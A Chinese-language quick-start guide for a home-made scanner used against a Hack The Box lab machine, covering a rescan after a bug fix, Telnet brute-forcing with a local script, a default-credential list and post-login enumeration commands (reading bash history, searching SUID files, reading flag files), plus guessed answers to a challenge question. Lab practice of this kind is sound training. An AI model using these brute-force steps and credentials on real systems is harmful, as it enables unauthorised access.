# 🚀 HTB快速测试指南

## ✅ 修复已完成

刚刚测试成功，发现了**端口23 (Telnet)**！

---

## 📋 3步完成测试

### 步骤1: 重启后端 (30秒)

**方法1: 使用脚本（推荐）**
```bash
backend\立即重启_HTB扫描已修复.bat
```

**方法2: 手动重启**
```bash
# 在运行后端的终端按 Ctrl+C
# 然后运行
python backend/main.py
```

### 步骤2: Web页面扫描 (1分钟)

1. 打开浏览器
2. 访问 http://localhost:5000
3. 输入目标：`10.129.98.72`
4. 点击"开始扫描"
5. ✅ 应该能看到端口23了！

**预期结果**：
```
✅ 开放端口 (1)
  - 23 (Telnet)
```

### 步骤3: 连接Telnet (2分钟)

**暴力破解（推荐）**：
```bash
python backend/connect_telnet.py brute
```

**手动连接**：
```bash
python backend/connect_telnet.py
```

---

## 🎯 HTB问题答案

**问题**：
> What tool do we use to interact with the operating system in order to issue commands via the command line?

**建议答案**（按顺序尝试）：

1. **`terminal`** ← 先试这个
2. `console`
3. `bash`
4. `cli`

---

## 🔥 获取Shell后的命令

登录成功后运行：

```bash
# 查看当前用户
whoami

# 查看系统信息
uname -a
cat /etc/os-release

# 查找flag
find / -name "user.txt" 2>/dev/null
find / -name "root.txt" 2>/dev/null

# 读取flag
cat /home/*/user.txt
cat /root/root.txt

# 查看权限
id
sudo -l

# 查找SUID文件
find / -perm -4000 2>/dev/null

# 查看网络连接
netstat -tulpn
ss -tulpn

# 查看进程
ps aux

# 查看定时任务
crontab -l
cat /etc/crontab

# 查看历史命令
history
cat ~/.bash_history
```

---

## 📊 常见Telnet凭据

```
用户名: root, admin, user, guest, test
密码: root, toor, password, 123456, admin, (空密码)

常见组合:
root:root
root:toor
root:password
admin:admin
user:user
guest:guest
```

---

## 🛠️ 工具脚本

### 1. 自动扫描
```bash
python backend/auto_scan_htb.py
```

### 2. Telnet连接
```bash
# 交互模式
python backend/connect_telnet.py

# 自动登录
python backend/connect_telnet.py auto root root

# 暴力破解
python backend/connect_telnet.py brute
```

### 3. 测试修复
```bash
python backend/test_htb_scan_fix.py
```

---

## ⚠️ 故障排除

### 问题1: 还是显示"主机离线"

**解决**：
- 确认后端已重启
- 清除浏览器缓存
- 重新扫描

### 问题2: 还是没有端口

**解决**：
- 检查VPN连接：`ping 10.129.98.72`
- 确认HTB靶机已启动
- 查看后端日志

### 问题3: Telnet连接失败

**解决**：
- 确认端口23开放
- 检查防火墙
- 尝试不同凭据

---

## 📝 修复内容

### 1. 主机存活检测
- ✅ 使用ping作为主要方法
- ✅ 检测20+个端口
- ✅ 默认返回True（继续扫描）

### 2. 端口扫描器
- ✅ 添加Python原生扫描
- ✅ nmap失败自动fallback
- ✅ 不需要管理员权限
- ✅ 批量异步扫描

### 3. 历史记录
- ✅ 修复序列化问题
- ✅ 扫描失败也保存

---

## 🎉 成功标志

### Web页面应该显示：
```
✅ 主机状态: 在线
✅ 开放端口: 1
✅ 端口23 (Telnet)
✅ 服务: Telnet
```

### 日志应该显示：
```
[INFO] Host 10.129.98.72 is alive
[INFO] Found open port: 23
[INFO] Service: telnet
[INFO] Scan completed
```

---

## 🚀 快速命令

```bash
# 1. 重启后端
backend\立即重启_HTB扫描已修复.bat

# 2. 测试扫描
python backend/test_htb_scan_fix.py

# 3. 自动扫描
python backend/auto_scan_htb.py

# 4. 连接Telnet
python backend/connect_telnet.py brute

# 5. 手动Telnet
telnet 10.129.98.72 23
```

---

**现在就开始吧！** 🎯

1. 运行 `backend\立即重启_HTB扫描已修复.bat`
2. Web页面扫描 `10.129.98.72`
3. 看到端口23后，运行 `python backend/connect_telnet.py brute`
4. 获取Shell，找到flag！

**HTB问题答案：`terminal`** 💡
